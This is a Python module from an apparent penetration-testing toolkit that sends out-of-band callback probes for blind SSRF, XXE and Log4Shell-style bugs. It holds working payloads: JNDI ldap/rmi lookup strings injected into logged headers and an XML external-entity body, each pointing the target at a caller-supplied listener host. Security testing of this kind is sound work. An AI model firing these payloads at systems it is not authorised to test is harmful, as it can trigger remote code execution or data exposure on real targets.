"""b.oast: sends a marker that calls home to an out-of-band listener the pentester already runs
(an interactsh-style server, a DNS logger, a request bin), for the bugs that a normal request and
response cannot show: blind SSRF, XXE, Log4Shell-style lookups, and the like.

This tool never runs a listener itself: it has no public address to hand out, and standing one up
is a job for the pentester's own infrastructure. It only sends the marker to the places such a
bug usually hides, and says where each one went, so the pentester can read the hit (or its
absence) on their own listener.
"""

from collections.abc import Mapping
from typing import Final

from app.tools.analyzers.common import finding, requester, result
from app.tools.analyzers.fetch import Fetcher, FetchError
from app.tools.parsers.schema import Confidence, Issue, Severity, ToolResult

# Headers a backend is known to log, index or pass to another system (a WAF, a log pipeline, a
# downstream service) more often than an ordinary header, which is what makes a blind injection
# into one of them worth testing.
PROBE_HEADERS: Final = (
    "User-Agent",
    "Referer",
    "X-Forwarded-For",
    "X-Api-Version",
)
JNDI_STYLES: Final = (
    "${{jndi:ldap://{host}/a}}",
    "${{jndi:rmi://{host}/a}}",
)


def xxe_body(host: str) -> str:
    """A document that asks an XML parser to fetch an external address while reading it."""
    return f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://{host}/xxe">]><r>&x;</r>'


def probe_targets(host: str, parameter: str | None) -> dict[str, str]:
    """What is sent, named by where it goes."""
    targets = {
        f"header:{name}": style.format(host=host)
        for name in PROBE_HEADERS
        for style in JNDI_STYLES[:1]
    }
    if parameter:
        targets[f"parameter:{parameter}"] = f"http://{host}/param"
    targets["body:xml"] = xxe_body(host)
    return targets


async def oast(values: Mapping[str, object], fetcher: Fetcher) -> ToolResult:
    """The handler: `url`, `callback` is the attacker-controlled host the listener answers on
    (no scheme, e.g. `abc123.oast.fun`), and `parameter`, a query parameter to try it in."""
    client = requester(fetcher)
    url = str(values["url"])
    host = str(values["callback"])
    parameter = str(values["parameter"]) if values.get("parameter") else None
    sent: list[str] = []
    errors: list[str] = []
    for name, value in probe_targets(host, parameter).items():
        place, _, key = name.partition(":")
        try:
            if place == "header":
                await fetcher.get(url, {key: value})
            elif place == "parameter":
                separator = "&" if "?" in url else "?"
                await fetcher.get(f"{url}{separator}{key}={value}")
            else:
                await client.request(
                    "POST", url, {"Content-Type": "application/xml"}, value.encode()
                )
            sent.append(name)
        except FetchError as error:
            errors.append(f"{name}: {error}")
    if not sent:
        return result("b.oast", [], warnings=errors[:5] or ["Nothing could be sent"])
    issue: Issue = finding(
        "oast",
        "sent",
        f"A callback to {host} was sent {len(sent)} ways",
        Severity.INFO,
        "Nothing here proves a hole: this tool cannot see your listener. Check it (DNS "
        "lookups and HTTP hits) for an interaction from this target over the next few "
        "minutes; one confirms blind SSRF, XXE or a log-processing injection at the place "
        "named below.",
        target=url,
        evidence=", ".join(sorted(sent)),
        confidence=Confidence.TENTATIVE,
    )
    return result("b.oast", [issue], warnings=errors[:5])
